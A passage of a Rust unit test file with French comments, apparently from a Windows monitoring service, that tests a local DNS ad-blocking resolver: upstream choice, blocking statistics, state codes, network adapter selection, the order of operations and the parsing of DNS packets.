    assert!(sans_tiers.contains("REPLI_TIERS.store(false") && !sans_tiers.contains("regler_amonts") && !sans_tiers.contains("appliquer_toutes"), "repli oublié sans rebranchement (R-v2-1)");
    let d = include_str!("dns_local.rs");
    let arr = &d[d.find("pub fn arreter_permanent()").unwrap()..];
    assert!(arr[..arr.find("\n}").unwrap()].contains("e.silence.store(false"), "plus de silence après l'arrêt");
}

/// Liste compilée et courte : Quad9 seul, nommé (exploitant, pays, filtre), adresses valides ; jamais par défaut ;
/// commande validée
#[test]
fn amont_tiers_compile_et_valide() {
    use crate::filtrage::{adresses_tiers, amont_tiers, AMONTS_TIERS};
    assert_eq!(AMONTS_TIERS.len(), 1);
    let q = amont_tiers("quad9").expect("quad9");
    assert!(q.exploitant.contains("Suisse") && q.filtre.contains("pas la publicité"));
    assert_eq!(adresses_tiers(q).len(), q.adresses.len());
    assert!(crate::commun::Config::default().filtrage.amont.is_empty(), "jamais par défaut");
    use crate::validation::valider;
    for v in ["reseau", "quad9"] {
        assert!(valider(&commande_json(&format!(r#"{{"Action":"filtrageAmont","Valeur":"{v}"}}"#))).is_ok(), "{v}");
    }
    for v in ["Quad9", "dns4eu", "9.9.9.9", ""] {
        assert!(valider(&commande_json(&format!(r#"{{"Action":"filtrageAmont","Valeur":"{v}"}}"#))).is_err(), "{v}");
    }
    assert!(!crate::validation::autorisee("filtrageAmont", crate::validation::Client::Autre));
}

// ------------------------------------------------------------ phase 7, PR 7.5a : état publié, compteurs, catégories

/// Derniers blocages : 50 au plus, un nom remonté au lieu d'être répété, 24 h de garde, le plus récent d'abord ;
/// compteurs par liste et par catégorie
#[test]
fn filtrage_derniers_blocages_bornes() {
    use crate::filtrage::{Categorie, StatsFiltrage, GARDE_DERNIERS_S, MAX_DERNIERS};
    let mut s = StatsFiltrage::default();
    for i in 0..(MAX_DERNIERS + 10) {
        s.noter(1000 + i as u64, format!("h{i}"), &format!("n{i}.pub.test"), Categorie::Publicite, "EasyPrivacy");
    }
    s.noter(2000, "h".into(), "n55.pub.test", Categorie::Publicite, "EasyList");
    let d = s.derniers(2000);
    assert_eq!(d.len(), MAX_DERNIERS);
    assert_eq!(d[0].nom, "n55.pub.test", "le plus récent d'abord");
    assert_eq!(d.iter().filter(|b| b.nom == "n55.pub.test").count(), 1, "remonté, pas répété");
    assert_eq!(s.par_liste.get("EasyPrivacy"), Some(&(MAX_DERNIERS as u64 + 10)));
    assert_eq!(s.par_categorie.get("publicité et pistage"), Some(&(MAX_DERNIERS as u64 + 11)));
    assert!(s.derniers(2000 + GARDE_DERNIERS_S).is_empty(), "plus de 24 h : oubliés");
}

/// Libellé de l'état publié
#[test]
fn filtrage_libelle_etat() {
    use crate::filtrage::libelle_etat;
    assert_eq!(libelle_etat(false, true, true, true, &[]), "inactif");
    assert_eq!(libelle_etat(true, true, true, false, &[]), "remise des cartes en attente");
    assert_eq!(libelle_etat(true, false, false, false, &[]), "suspendu : résolveur local non lancé");
    assert_eq!(libelle_etat(true, false, true, true, &[]), "suspendu : amont injoignable");
    assert_eq!(libelle_etat(true, false, true, false, &["Wi-Fi".into()]), "contourné sur la carte Wi-Fi");
    assert_eq!(libelle_etat(true, false, true, false, &[]), "actif");
}

/// T-18 : état du filtrage en code stable (`EtatCode` de filtrage-etat.json), mêmes cas et même ordre que le libellé, plus
/// « ActifSansCategorie » (le filtrage tourne mais rien n'est bloqué)
#[test]
fn t18_filtrage_code_etat() {
    use crate::filtrage::{code_etat, libelle_etat};
    assert_eq!(code_etat(false, true, true, true, &[], true), "Inactif");
    assert_eq!(code_etat(true, true, true, false, &[], false), "RemiseEnAttente");
    assert_eq!(code_etat(true, false, false, false, &[], false), "SuspenduResolveur");
    assert_eq!(code_etat(true, false, true, true, &[], false), "SuspenduAmont");
    assert_eq!(code_etat(true, false, true, false, &["Wi-Fi".into()], true), "Contourne");
    assert_eq!(code_etat(true, false, true, false, &[], true), "ActifSansCategorie");
    assert_eq!(code_etat(true, false, true, false, &[], false), "Actif");
    // Tous les cas : le code suit le libellé publié jusqu'ici
    for bits in 0..64u8 {
        let b = |i: u8| bits >> i & 1 == 1;
        let contournees: Vec<String> = if b(4) { vec!["Wi-Fi".into()] } else { Vec::new() };
        let libelle = libelle_etat(b(0), b(1), b(2), b(3), &contournees);
        let attendu = match libelle.as_str() {
            "inactif" => "Inactif",
            "remise des cartes en attente" => "RemiseEnAttente",
            "suspendu : résolveur local non lancé" => "SuspenduResolveur",
            "suspendu : amont injoignable" => "SuspenduAmont",
            "actif" if b(5) => "ActifSansCategorie",
            "actif" => "Actif",
            l if l.starts_with("contourné sur la carte ") => "Contourne",
            l => panic!("libellé inattendu : {l}"),
        };
        assert_eq!(code_etat(b(0), b(1), b(2), b(3), &contournees, b(5)), attendu, "cas {bits:06b}");
    }
    // Câblage : publié avec le libellé, d'après les catégories actives
    let m = include_str!("moniteur.rs").replace("\r\n", "\n");
    let f = &m[m.find("fn etat_filtrage(").unwrap()..];
    let f = &f[..f.find("\n}").unwrap()];
    assert!(f.contains("etat_code: crate::filtrage::code_etat(config.filtrage.actif, remise, resolveur, silence, &contournees, categories.is_empty()).into(),"));
    assert!(f.contains("etat: crate::filtrage::libelle_etat(config.filtrage.actif, remise, resolveur, silence, &contournees),"));
}

/// DNS-003 (S164-05) : Critique, PID et chemin du programme qui tient le port, cartes nommées
#[test]
fn filtrage_alerte_port_dns_tenu() {
    let a = crate::moniteur::alerte_port_dns_tenu(Some(42), r"C:\outil\dns.exe", &["Ethernet".into()]);
    assert_eq!((a.regle.as_str(), a.niveau.as_str(), a.pid), ("DNS-003", "Critique", Some(42)));
    assert!(a.raisons.contains("processus 42") && a.raisons.contains("adresse non vérifiée") && a.raisons.contains("Ethernet") && a.destination == "127.0.0.1:53", "{}", a.raisons);
    assert!(crate::moniteur::alerte_port_dns_tenu(None, "", &["Wi-Fi".into()]).raisons.contains("programme inconnu"));
    assert_eq!(crate::collectes::besoins("DNS-003"), &[&[crate::collectes::Collecte::ConfigDns][..]]);
}

/// Commande filtrageCategories : noms connus seulement ; vide accepté (aucune catégorie)
#[test]
fn filtrage_commande_categories() {
    use crate::validation::{autorisee, valider, Client};
    for v in ["", "publicite", "securite,publicite", " publicite , securite "] {
        assert!(valider(&commande_json(&format!(r#"{{"Action":"filtrageCategories","Valeur":"{v}"}}"#))).is_ok(), "{v:?}");
    }
    for v in ["pub", "publicite,inconnue", "Publicite"] {
        assert!(valider(&commande_json(&format!(r#"{{"Action":"filtrageCategories","Valeur":"{v}"}}"#))).is_err(), "{v:?}");
    }
    assert!(!autorisee("filtrageCategories", Client::Autre));
}

/// Données de navigation (dossier, § 4.7) : l'état du filtrage n'entre ni dans etat.json ni dans l'API
#[test]
fn filtrage_etat_hors_api() {
    let m = include_str!("moniteur.rs");
    assert!(m.contains(r#"commun::ecrire("filtrage-etat.json""#));
    let etat = &m[m.find(r#"commun::ecrire("etat.json", &Etat {"#).unwrap()..];
    let etat = &etat[..etat.find("});").unwrap()];
    assert!(!etat.contains("filtrage"), "etat.json sans données du filtrage");
    assert!(!include_str!("api.rs").contains("filtrage-etat"), "l'API ne sert pas filtrage-etat.json");
}

// ------------------------------------------------------------ phase 7, PR 7.4 : activation sur les cartes

fn origine_essai(dns4: &[&str], dns6: &[&str]) -> crate::filtrage_cartes::OrigineCarte {
    crate::filtrage_cartes::OrigineCarte {
        id: "{00000000-0000-0000-0000-000000000001}".into(), nom: "Ethernet".into(),
        dns4: dns4.iter().map(|s| s.to_string()).collect(), dns6: dns6.iter().map(|s| s.to_string()).collect(), ..Default::default()
    }
}

/// Valeurs réglées : résolveur local d'abord, serveurs d'origine en secours (IPv4 et IPv6)
#[test]
fn activation_valeurs_reglees() {
    use crate::filtrage_cartes::valeurs_activees;
    assert_eq!(valeurs_activees(&origine_essai(&["192.0.2.1", "192.0.2.2"], &["2001:db8::1"])),
        ("127.0.0.1,192.0.2.1,192.0.2.2".to_string(), "::1,2001:db8::1".to_string()));
    assert_eq!(valeurs_activees(&origine_essai(&["192.0.2.1"], &[])), ("127.0.0.1,192.0.2.1".to_string(), "::1".to_string()));
}

/// Origine : cartes physiques seulement ; NameServer statique relu (vide : DHCP) ; serveurs effectifs sans boucle locale,
/// sans adresse de lien local à zone, 3 au plus par famille
#[test]
fn activation_origine_des_cartes() {
    use crate::dns_surveillance::CarteDns;
    use crate::filtrage_cartes::origine_de;
    let carte = |id: &str, t: u32, dns: &[&str]| CarteDns { id: id.into(), nom: id.into(), type_carte: t, dns: dns.iter().map(|s| s.to_string()).collect(), materielle: true, ..Default::default() };
    let ns = |pile: &str, id: &str| if pile == "Tcpip" && id == "{S}" { "192.0.2.53".to_string() } else { String::new() };
    let o = origine_de(&[
        carte("{D}", 6, &["192.0.2.1", "127.0.0.1", "fe80::1%12", "2001:db8::1", "::1", "0.0.0.0"]),
        carte("{S}", 71, &["192.0.2.53", "198.51.100.1", "198.51.100.2", "198.51.100.3"]),
        carte("{V}", 131, &["198.51.100.9"]),
        carte("", 6, &["198.51.100.8"]),
    ], &ns);
    assert_eq!(o.len(), 2, "carte virtuelle et carte sans identifiant écartées");
    assert_eq!((o[0].ns4.as_str(), o[0].dns4.clone(), o[0].dns6.clone()), ("", vec!["192.0.2.1".to_string()], vec!["2001:db8::1".to_string()]));
    assert_eq!((o[1].ns4.as_str(), o[1].dns4.len()), ("192.0.2.53", 3));
}

/// Constat T-9 (audit du 2026-11-23) : les cartes virtuelles de type Ethernet (commutateurs Hyper-V « vEthernet », WSL,
/// Docker, TAP des VPN) ne sont jamais réglées. Critère lu dans Windows (HardwareInterface ET ConnectorPresent de
/// MIB_IF_ROW2), jamais le nom ; lecture impossible : carte tenue pour virtuelle. Liste publiée avant l'activation par le
/// même relevé qu'elle
#[test]
fn activation_cartes_virtuelles_ecartees() {
    use crate::dns_surveillance::{filtrable, materielle_selon, CarteDns};
    assert!(materielle_selon(0b0000_0101), "carte matérielle avec connecteur");
    assert!(materielle_selon(0xFF));
    assert!(!materielle_selon(0b0000_0001), "HardwareInterface seul");
    assert!(!materielle_selon(0b0000_0100), "ConnectorPresent seul");
    assert!(!materielle_selon(0), "vEthernet, TAP : aucun des deux");
    assert!(!materielle_selon(0b1111_1010));
    let carte = |id: &str, nom: &str, t: u32, m: bool| CarteDns { id: id.into(), nom: nom.into(), type_carte: t, materielle: m, dns: vec!["192.0.2.1".into()], ..Default::default() };
    let cartes = [
        carte("{P}", "Ethernet", 6, true),
        carte("{V}", "vEthernet (Default Switch)", 6, false),
        carte("{A}", "Ethernet 2", 6, false),
        carte("{W}", "Wi-Fi", 71, true),
        carte("{T}", "Tunnel", 131, true),
        carte("", "Ethernet 3", 6, true),
    ];
    assert_eq!(cartes.iter().filter(|c| filtrable(c)).map(|c| c.id.as_str()).collect::<Vec<_>>(), vec!["{P}", "{W}"]);
    let o = crate::filtrage_cartes::origine_de(&cartes, &|_: &str, _: &str| String::new());
    assert_eq!(o.iter().map(|c| c.nom.as_str()).collect::<Vec<_>>(), vec!["Ethernet", "Wi-Fi"], "le nom ne décide rien");
    assert_eq!(crate::dns_local::amonts(&[carte("{V}", "Ethernet", 6, false)]), Vec::<std::net::IpAddr>::new(), "essai : carte virtuelle écartée");
    let s = include_str!("dns_surveillance.rs");
    let r = &s[s.find("pub fn releve()").unwrap()..];
    assert!(r.contains("drapeaux_interface((*a).Luid).is_some_and(materielle_selon)"), "lu dans Windows, échec : virtuelle");
    let m = include_str!("moniteur.rs");
    let e = &m[m.find("fn etat_filtrage(").unwrap()..];
    let e = &e[..e.find("\n}\n").or_else(|| e.find("\r\n}\r\n")).unwrap()];
    assert!(e.contains("cartes_a_regler") && e.contains("fc::releve_origine()"), "liste publiée par le relevé de l'activation");
    let a = &m[m.find("fn activer_filtrage(").unwrap()..];
    assert!(a.contains("fc::releve_origine()"));
}

/// Constat T-10 (audit du 2026-11-23) : les adresses site-local par défaut de Windows (`fec0:0:0:ffff::1`, `::2`, `::3`,
/// et tout `fec0::/10`) et le lien local sans zone ne sont ni amonts ni secours ; l'essai essaie l'IPv4 d'abord, comme
/// le mode permanent ; une origine enregistrée avant la correction n'en garde rien au réglage
#[test]
fn activation_amonts_sans_site_local() {
    use crate::dns_surveillance::CarteDns;
    use crate::filtrage_cartes::{amont_utilisable, origine_de, valeurs_activees};
    let ip = |s: &str| s.parse::<std::net::IpAddr>().unwrap();
    for non in ["fec0:0:0:ffff::1", "fec0:0:0:ffff::2", "fec0:0:0:ffff::3", "feff::1", "fe80::1", "febf::1", "::1", "::", "127.0.0.1", "0.0.0.0", "ff02::fb", "224.0.0.251", "255.255.255.255"] {
        assert!(!amont_utilisable(&ip(non)), "{non}");
    }
    for oui in ["192.0.2.254", "2001:db8::53", "fd00::53", "fc00::1"] {
        assert!(amont_utilisable(&ip(oui)), "{oui}");
    }
    let c = CarteDns { id: "{P}".into(), nom: "Ethernet".into(), type_carte: 6, materielle: true,
        dns: ["fec0:0:0:ffff::1", "fec0:0:0:ffff::2", "fec0:0:0:ffff::3", "192.0.2.254"].iter().map(|s| s.to_string()).collect(), ..Default::default() };
    let o = origine_de(std::slice::from_ref(&c), &|_: &str, _: &str| String::new());
    assert_eq!((o[0].dns4.clone(), o[0].dns6.clone()), (vec!["192.0.2.254".to_string()], Vec::<String>::new()));
    assert_eq!(valeurs_activees(&o[0]), ("127.0.0.1,192.0.2.254".to_string(), "::1".to_string()));
    assert_eq!(crate::dns_local::amonts(std::slice::from_ref(&c)), vec![ip("192.0.2.254")]);
    let ancienne = origine_essai(&["192.0.2.254"], &["fec0:0:0:ffff::1", "2001:db8::53"]);
    assert_eq!(valeurs_activees(&ancienne).1, "::1,2001:db8::53", "origine enregistrée avant la correction");
    let mixte = CarteDns { dns: ["2001:db8::53", "fec0:0:0:ffff::1", "192.0.2.53"].iter().map(|s| s.to_string()).collect(), ..c };
    assert_eq!(crate::dns_local::amonts(&[mixte]), vec![ip("192.0.2.53"), ip("2001:db8::53")], "IPv4 d'abord");
    let m = include_str!("moniteur.rs");
    let a = &m[m.find("fn amonts_origine(").unwrap()..];
    assert!(a[..a.find("\n}").unwrap()].contains("amont_utilisable"), "mode permanent : même filtre");
}

/// Audit de #281, S281-02 : un NameServer illisible compte comme « encore sur la boucle » (le port n'est pas relâché) et
/// n'est jamais une vérification réussie, même pour un retour au DHCP ; origine illisible : rien n'est enregistré
#[test]
fn activation_registre_illisible_sur_la_boucle() {
    use crate::filtrage_cartes::{reglage_verifie, sur_la_boucle_lu};
    assert!(sur_la_boucle_lu(None, Some("")), "IPv4 illisible");
    assert!(sur_la_boucle_lu(Some(""), None), "IPv6 illisible");
    assert!(sur_la_boucle_lu(Some("192.0.2.1,127.0.0.1"), Some("")));
    assert!(sur_la_boucle_lu(Some(""), Some("::1 2001:db8::1")));
    assert!(!sur_la_boucle_lu(Some(""), Some("")), "rendue (DHCP, ou clé absente)");
    assert!(!sur_la_boucle_lu(Some("192.0.2.1"), Some("2001:db8::1")));
    assert!(reglage_verifie(Some(""), Some(""), "", ""));
    assert!(!reglage_verifie(None, Some(""), "", ""), "retour au DHCP non vérifiable");
    assert!(!reglage_verifie(Some(""), None, "", ""));
    assert!(reglage_verifie(Some("127.0.0.1 192.0.2.1"), Some("::1"), "127.0.0.1,192.0.2.1", "::1"));
    assert!(!reglage_verifie(Some("192.0.2.1"), Some(""), "127.0.0.1,192.0.2.1", ""));
    let f = include_str!("filtrage_cartes.rs");
    let corps = |nom: &str| { let d = f.find(nom).unwrap(); &f[d..d + f[d..].find("\n}").unwrap()] };
    assert!(corps("pub fn encore_sur_la_boucle(").contains("sur_la_boucle_lu(registre_ns_lu("));
    assert!(corps("fn regler_et_verifier(").contains("reglage_verifie(lu4.as_deref(), lu6.as_deref()"));
    let o = corps("pub fn releve_origine(");
    assert!(o.find("is_none()").unwrap() < o.find("origine_de(").unwrap(), "origine illisible refusée avant d'être enregistrée");
    let lu = corps("fn registre_ns_lu(");
    assert!(lu.matches("Err(_) => return None").count() + lu.matches("Err(_) => None").count() == 2, "autre erreur que « absent » : illisible");
}

/// Constat B-3-01 (audit du 2026-11-23) : réglage des cartes en échec à l'activation et remise ratée elle aussi : tant
/// qu'une carte pointe sur la boucle locale, le résolveur garde le port (simple relais) et la remise est mise en attente,
/// jamais « cartes rendues » ; sinon tout est rendu
#[test]
fn activation_remise_ratee_garde_le_port() {
    use crate::filtrage_cartes::apres_echec_reglage;
    let (garder, m) = apres_echec_reglage(&["Ethernet".to_string()], "refus de l'API");
    assert!(garder);
    assert!(m.contains("remise incomplète") && m.contains("Ethernet") && m.contains("garde le port 53") && m.contains("refus de l'API") && !m.contains("cartes rendues"), "{m}");
    let (garder, m) = apres_echec_reglage(&[], "refus de l'API");
    assert!(!garder);
    assert_eq!(m, "Réglage des cartes en échec, cartes rendues : refus de l'API");
    let src = include_str!("moniteur.rs");
    let act = &src[src.find("fn activer_filtrage(").unwrap()..];
    let echec = &act[act.find("if let Err(e) = fc::appliquer_toutes(&origine)").unwrap()..];
    let echec = &echec[..echec.find("return Err(m);").expect("message de la décision")];
    assert!(echec.find("encore_sur_la_boucle").unwrap() < echec.find("apres_echec_reglage").unwrap());
    let garde = &echec[echec.find("if garder {").unwrap()..echec.find("} else {").unwrap()];
    assert!(garde.contains("RESTAURATION_EN_ATTENTE.store(true") && !garde.contains("arreter_permanent") && !garde.contains("effacer_origine"), "port et origine gardés");
}

/// Une carte déjà réglée sur le résolveur local n'est jamais enregistrée comme origine (on la rendrait au résolveur)
#[test]
fn activation_carte_deja_reglee_refusee() {
    use crate::filtrage_cartes::{deja_reglee, meme_liste, OrigineCarte};
    assert!(deja_reglee(&OrigineCarte { ns4: "127.0.0.1,192.0.2.1".into(), ..Default::default() }));
    assert!(deja_reglee(&OrigineCarte { ns6: "::1 2001:db8::1".into(), ..Default::default() }));
    assert!(!deja_reglee(&OrigineCarte { ns4: "192.0.2.1,127.0.0.1".into(), ..Default::default() }));
    assert!(!deja_reglee(&OrigineCarte::default()));
    assert!(meme_liste("127.0.0.1,192.0.2.1", "127.0.0.1 192.0.2.1") && meme_liste("", " ") && !meme_liste("a,b", "b,a"));
}

/// Carte disparue depuis l'activation (relecture de #164, constat 2) : l'API refuse, la clé existe → registre écrit ;
/// plus de clé → comptée comme rendue ; jamais un blocage de la désactivation, de l'arrêt ou de la désinstallation
#[test]
fn activation_carte_absente() {
    use crate::filtrage_cartes::{remise, Remise};
    assert_eq!(remise(true, true, true), Ok(Remise::Api));
    assert_eq!(remise(true, false, false), Ok(Remise::Api));
    assert_eq!(remise(false, false, true), Ok(Remise::Registre));
    assert_eq!(remise(false, false, false), Ok(Remise::Rien));
    // Audit de #164, S164-06 : carte présente refusée par l'API → erreur (port gardé), jamais le registre seul
    assert_eq!(remise(false, true, true), Err(()));
    assert_eq!(remise(false, true, false), Err(()));
    let f = include_str!("filtrage_cartes.rs");
    let d = f.find("fn regler_et_verifier(").unwrap();
    let corps = &f[d..d + f[d..].find("\n}").unwrap()];
    assert!(corps.contains("Remise::Registre) => ecrire_registre(&g") && corps.contains("Remise::Rien) => return Ok(())"));
    assert!(corps.find("let g = guid(&o.id)?").unwrap() < corps.find("regler(&o.id").unwrap(), "GUID validé avant tout appel");
    assert!(corps.find("remise(").unwrap() < corps.find("registre_ns_lu(").unwrap(), "vérification après la remise choisie");
}

/// Refus (D7-5) : suffixe DNS principal (poste joint à un domaine), stratégie DNS ou NRPT
#[test]
fn activation_refusee_domaine_ou_strategie() {
    use crate::filtrage_cartes::refus;
    assert!(refus("ad.exemple.test", false).is_some_and(|r| r.contains("domaine")));
    assert!(refus("", true).is_some_and(|r| r.contains("NRPT")));
    assert!(refus("  ", false).is_none());
    assert!(crate::validation::valider(&commande_json(r#"{"Action":"filtrage","Valeur":"on"}"#)).is_ok());
    assert!(crate::validation::valider(&commande_json(r#"{"Action":"filtrage","Valeur":"activer"}"#)).is_err());
    assert!(!crate::validation::autorisee("filtrage", crate::validation::Client::Autre));
}

/// Ordre des opérations (préalables de l'audit de #161) : origine enregistrée avant tout réglage ; résolveur lancé et
/// contrôlé avant les cartes ; cartes rendues AVANT l'arrêt du résolveur (désactivation et arrêt du service)
#[test]
fn activation_ordre_des_operations() {
    let m = include_str!("moniteur.rs");
    let corps = |nom: &str| { let d = m.find(nom).unwrap_or_else(|| panic!("{nom}")); &m[d..d + m[d..].find("\n}\n").or_else(|| m[d..].find("\r\n}\r\n")).unwrap()] };
    let ordre = |c: &str, a: &str, b: &str| c.find(a).unwrap_or_else(|| panic!("{a}")) < c.find(b).unwrap_or_else(|| panic!("{b}"));
    let act = corps("fn activer_filtrage(");
    assert!(ordre(act, "commun::ecrire(fc::FICHIER", "demarrer_permanent"), "origine enregistrée d'abord");
    assert!(ordre(act, "demarrer_permanent", "repond_localement") && ordre(act, "repond_localement", "appliquer_toutes"));
    let des = corps("fn desactiver_filtrage(");
    assert!(ordre(des, "restaurer_toutes", "arreter_permanent"), "cartes rendues avant le résolveur arrêté");
    assert!(des.contains("map_err") && des.find("?;").is_some(), "carte non rendue : erreur, résolveur gardé");
    let arr = &m[m.find("pub fn arreter(&mut self)").unwrap()..];
    assert!(ordre(arr, "restaurer_toutes", "arreter_permanent"), "arrêt du service : cartes rendues d'abord");
    // Audit de #164, S164-04 : un seul verrou des opérations sur les cartes, pris par chacune d'elles
    for f in ["fn activer_filtrage(", "fn desactiver_filtrage(", "fn reprendre_filtrage("] {
        assert!(corps(f).contains("verrou_cartes()"), "{f} sans le verrou des cartes");
    }
    assert!(arr[..arr.find("arreter_permanent").unwrap()].contains("verrou_cartes()"), "arrêt sans le verrou des cartes");
    let sonde = corps("fn demarrer_sonde_filtrage(");
    let apres = &sonde[sonde.find("sonder(").unwrap()..];
    assert!(apres.contains("verrou_cartes()") && apres.contains("RESTAURATION_EN_ATTENTE.load"), "sonde : verrou après la sonde lente, état revérifié");
    let rep = corps("fn reprendre_filtrage(");
    assert!(ordre(rep, "demarrer_permanent", "appliquer_toutes"), "démarrage : cartes réglées seulement après le résolveur");
    // Audit de #164, S164-01 : au démarrage, le port est pris avant toute remise, et relâché seulement après une remise
    // vérifiée (aucune carte sur la boucle locale) ; reprise ratée : cartes rendues en tenant le port
    assert!(ordre(rep, "demarrer_permanent", "restaurer_toutes"), "port pris avant toute remise");
    let sans = &rep[rep.find("if !reprendre {").unwrap()..];
    assert!(ordre(sans, "encore_sur_la_boucle", "arreter_permanent"), "port relâché seulement sans carte sur la boucle");
    let rate = &rep[rep.find("Err(e) => {\n            // Cartes rendues EN TENANT").or_else(|| rep.find("Err(e) => {\r\n            // Cartes rendues EN TENANT")).unwrap()..];
    assert!(!rate[..rate.find("marquer_silence").unwrap()].contains("arreter_permanent"), "reprise ratée : port gardé");
}

/// Requête construite par le résolveur (sonde, contrôle) : relue telle quelle
#[test]
fn activation_requete_de_controle() {
    use crate::dns_local::{lire_requete, requete, Lecture, MAX_UDP};
    match lire_requete(&requete(7, "www.msftconnecttest.com", 1), MAX_UDP) {
        Lecture::Requete(r) => assert_eq!((r.id, r.question.nom.as_str(), r.question.type_), (7, "www.msftconnecttest.com", 1)),
        a => panic!("{a:?}"),
    }
    torturer_texte("a.b.test", &mut |t| { let _ = lire_requete(&requete(1, t, 1), crate::dns_local::MAX_TCP); });
}

// ------------------------------------------------------------ phase 7, PR 7.3 : résolveur local (non branché)

/// Requête DNS d'essai : identifiant, RD, une question (nom, type, classe IN)
fn requete_dns(id: u16, nom: &str, type_: u16) -> Vec<u8> {
    let mut v = id.to_be_bytes().to_vec();
    v.extend_from_slice(&[0x01, 0x00, 0, 1, 0, 0, 0, 0, 0, 0]);
    for e in nom.split('.').filter(|e| !e.is_empty()) {
        v.push(e.len() as u8);
        v.extend_from_slice(e.as_bytes());
    }
    v.push(0);
    v.extend_from_slice(&type_.to_be_bytes());
    v.extend_from_slice(&1u16.to_be_bytes());
    v
}

fn requete_lue(p: &[u8]) -> crate::dns_local::Requete {
    match crate::dns_local::lire_requete(p, crate::dns_local::MAX_UDP) {
        crate::dns_local::Lecture::Requete(r) => r,
        autre => panic!("requête attendue : {autre:?}"),
    }
}

/// Requête bornée : deux questions, nom de plus de 253 caractères, pointeur de compression, paquet tronqué, trop long,
/// opcode autre que 0 : FORMERR, rien relayé ; une réponse (bit QR) ou un paquet sans en-tête : ignorés
#[test]
fn dns_requete_bornee() {
    use crate::dns_local::{lire_requete, Lecture, MAX_TCP, MAX_UDP};
    let bonne = requete_dns(0x1234, "pub.test", 1);
    let r = requete_lue(&bonne);
    assert_eq!((r.id, r.question.nom.as_str(), r.question.type_, r.question.classe), (0x1234, "pub.test", 1, 1));
    assert_eq!(r.question.brute, bonne[12..].to_vec());
    let formerr = |p: &[u8]| lire_requete(p, MAX_UDP) == Lecture::Formerr(0x1234);
    let mut deux = bonne.clone();
    deux[5] = 2;
    assert!(formerr(&deux), "deux questions");
    let long = format!("{}.test", vec!["a".repeat(63); 4].join("."));
    assert!(formerr(&requete_dns(0x1234, &long, 1)), "nom de plus de 253 caractères");
    let etiquettes = vec!["a"; 128].join(".");
    assert!(formerr(&requete_dns(0x1234, &etiquettes, 1)), "plus de 127 étiquettes");
    let mut pointeur = bonne[..12].to_vec();
    pointeur.extend_from_slice(&[0xC0, 0x0C, 0, 1, 0, 1]);
    assert!(formerr(&pointeur), "pointeur de compression dans la question");
    assert!(formerr(&bonne[..bonne.len() - 2]), "paquet tronqué (classe absente)");
    assert!(formerr(&bonne[..14]), "nom tronqué");
    let mut trop = bonne.clone();
    trop.resize(MAX_UDP + 1, 0);
    assert!(formerr(&trop), "plus de 512 octets en UDP");
    assert!(matches!(lire_requete(&trop, MAX_TCP), Lecture::Requete(_)), "admis en TCP (EDNS ou remplissage)");
    let mut opcode = bonne.clone();
    opcode[2] |= 0x10;
    assert!(formerr(&opcode), "opcode autre que QUERY");
    let mut point = bonne[..12].to_vec();
    point.extend_from_slice(&[3, b'a', b'.', b'b', 0, 0, 1, 0, 1]);
    assert!(formerr(&point), "point dans une étiquette");
    let mut reponse = bonne.clone();
    reponse[2] |= 0x80;
    assert_eq!(lire_requete(&reponse, MAX_UDP), Lecture::Ignoree, "réponse : ignorée");
    assert_eq!(lire_requete(&bonne[..11], MAX_UDP), Lecture::Ignoree, "sans en-tête");
    let f = crate::dns_local::reponse_formerr(0x1234);
    assert_eq!((f.len(), f[3] & 0x0F, f[2] & 0x80), (12, 1, 0x80));
}

/// Nom bloqué : A 0.0.0.0, AAAA ::, type 65 (HTTPS) vide ; identifiant et question repris ; TTL 60 s
#[test]
fn dns_reponse_bloquee_a_aaaa_https() {
    use crate::dns_local::reponse_bloquee;
    for (type_, donnees) in [(1u16, vec![0u8; 4]), (28, vec![0u8; 16])] {
        let p = requete_dns(0xBEEF, "pub.test", type_);
        let v = reponse_bloquee(&requete_lue(&p));
        assert_eq!(&v[..2], &[0xBE, 0xEF]);
        assert_eq!(v[2] & 0x80, 0x80, "réponse");
        assert_eq!(v[2] & 0x01, 0x01, "RD repris");
        assert_eq!(v[3] & 0x0F, 0, "NOERROR");
        assert_eq!(&v[4..8], &[0, 1, 0, 1], "une question, une réponse");
        let q = &p[12..];
        assert_eq!(&v[12..12 + q.len()], q, "question reprise");
        let r = &v[12 + q.len()..];
        assert_eq!(&r[..2], &[0xC0, 0x0C]);
        assert_eq!(u16::from_be_bytes([r[2], r[3]]), type_);
        assert_eq!(u32::from_be_bytes([r[6], r[7], r[8], r[9]]), 60);
        assert_eq!(u16::from_be_bytes([r[10], r[11]]) as usize, donnees.len());
        assert_eq!(&r[12..], &donnees[..]);
    }
    let p = requete_dns(7, "pub.test", 65);
    let v = reponse_bloquee(&requete_lue(&p));
    assert_eq!(&v[4..8], &[0, 1, 0, 0], "NODATA : aucune réponse");
    assert_eq!(v.len(), p.len());
}

/// Réponse d'amont : identifiant, bit de réponse, question (nom sans la casse, type et classe à l'identique) ; sinon
/// rejetée
#[test]
fn dns_reponse_amont_mal_assortie_ignoree() {
    use crate::dns_local::{avec_id, reponse_assortie};
    let p = requete_dns(0x0102, "pub.test", 1);
    let q = &p[12..];
    let mut rep = p.clone();
    rep[2] |= 0x80;
    assert!(reponse_assortie(&rep, 0x0102, q));
    assert!(!reponse_assortie(&rep, 0x0103, q), "autre identifiant");
    assert!(!reponse_assortie(&p, 0x0102, q), "pas une réponse");
    let autre = { let mut a = requete_dns(0x0102, "pub.tesu", 1); a[2] |= 0x80; a };
    assert!(!reponse_assortie(&autre, 0x0102, q), "autre question");
    let casse = { let mut a = requete_dns(0x0102, "PuB.TeSt", 1); a[2] |= 0x80; a };
    assert!(reponse_assortie(&casse, 0x0102, q), "casse changée par l'amont (0x20)");
    let type_ = { let mut a = requete_dns(0x0102, "pub.test", 28); a[2] |= 0x80; a };
    assert!(!reponse_assortie(&type_, 0x0102, q), "autre type");
    assert!(!reponse_assortie(&rep[..14], 0x0102, q), "tronquée");
    assert_eq!(&avec_id(&rep, 0xABCD)[..2], &[0xAB, 0xCD]);
    assert_eq!(&avec_id(&rep, 0xABCD)[2..], &rep[2..]);
}

/// Nom spécial de Firefox : NXDOMAIN quand le filtrage est actif, relayé sinon ; nom bloqué : réponse locale seulement
/// quand le filtrage est actif
#[test]
fn dns_canari_firefox() {
    use crate::dns_local::{traiter, Action, CANARI};
    let bloque = |n: &str| n == "pub.test";
    let r = requete_lue(&requete_dns(9, CANARI, 1));
    match traiter(&r, true, &bloque) {
        Action::Repondre(v) => assert_eq!((v[3] & 0x0F, &v[6..8]), (3, &[0u8, 0][..]), "NXDOMAIN sans réponse"),
        a => panic!("{a:?}"),
    }
    assert_eq!(traiter(&r, false, &bloque), Action::Relayer);
